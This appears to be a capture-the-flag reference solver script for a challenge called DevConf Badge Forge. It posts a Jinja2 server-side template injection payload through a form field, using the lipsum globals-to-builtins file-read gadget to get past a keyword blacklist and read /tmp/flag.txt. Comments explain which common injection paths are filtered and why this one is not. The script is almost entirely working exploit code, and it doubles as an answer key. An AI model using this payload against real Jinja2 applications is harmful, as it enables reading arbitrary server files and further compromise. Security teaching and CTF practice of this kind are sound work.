#!/usr/bin/env python3
"""
Reference solver for DevConf Badge Forge - SSTI (Jinja2) with a keyword filter.
Usage: python3 solve.py http://HOST:8003
"""
import re
import sys

import requests

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8003").rstrip("/")

# Lazy paths (config / os.popen / __mro__.__subclasses__) are blocked, so use the
# Jinja builtins file-read gadget. lipsum is a Jinja global; attribute access on
# __builtins__ falls back to item access, so .open resolves whether it's a dict
# or module. None of these tokens hit the blacklist.
payload = "{{ lipsum.__globals__.__builtins__.open('/tmp/flag.txt').read() }}"

r = requests.post(base + "/", data={"name": "Ada", "message": payload})
m = re.search(r"flag\{[^}]+\}", r.text)
print(m.group(0) if m else "flag not found (response below)\n" + r.text[:500])
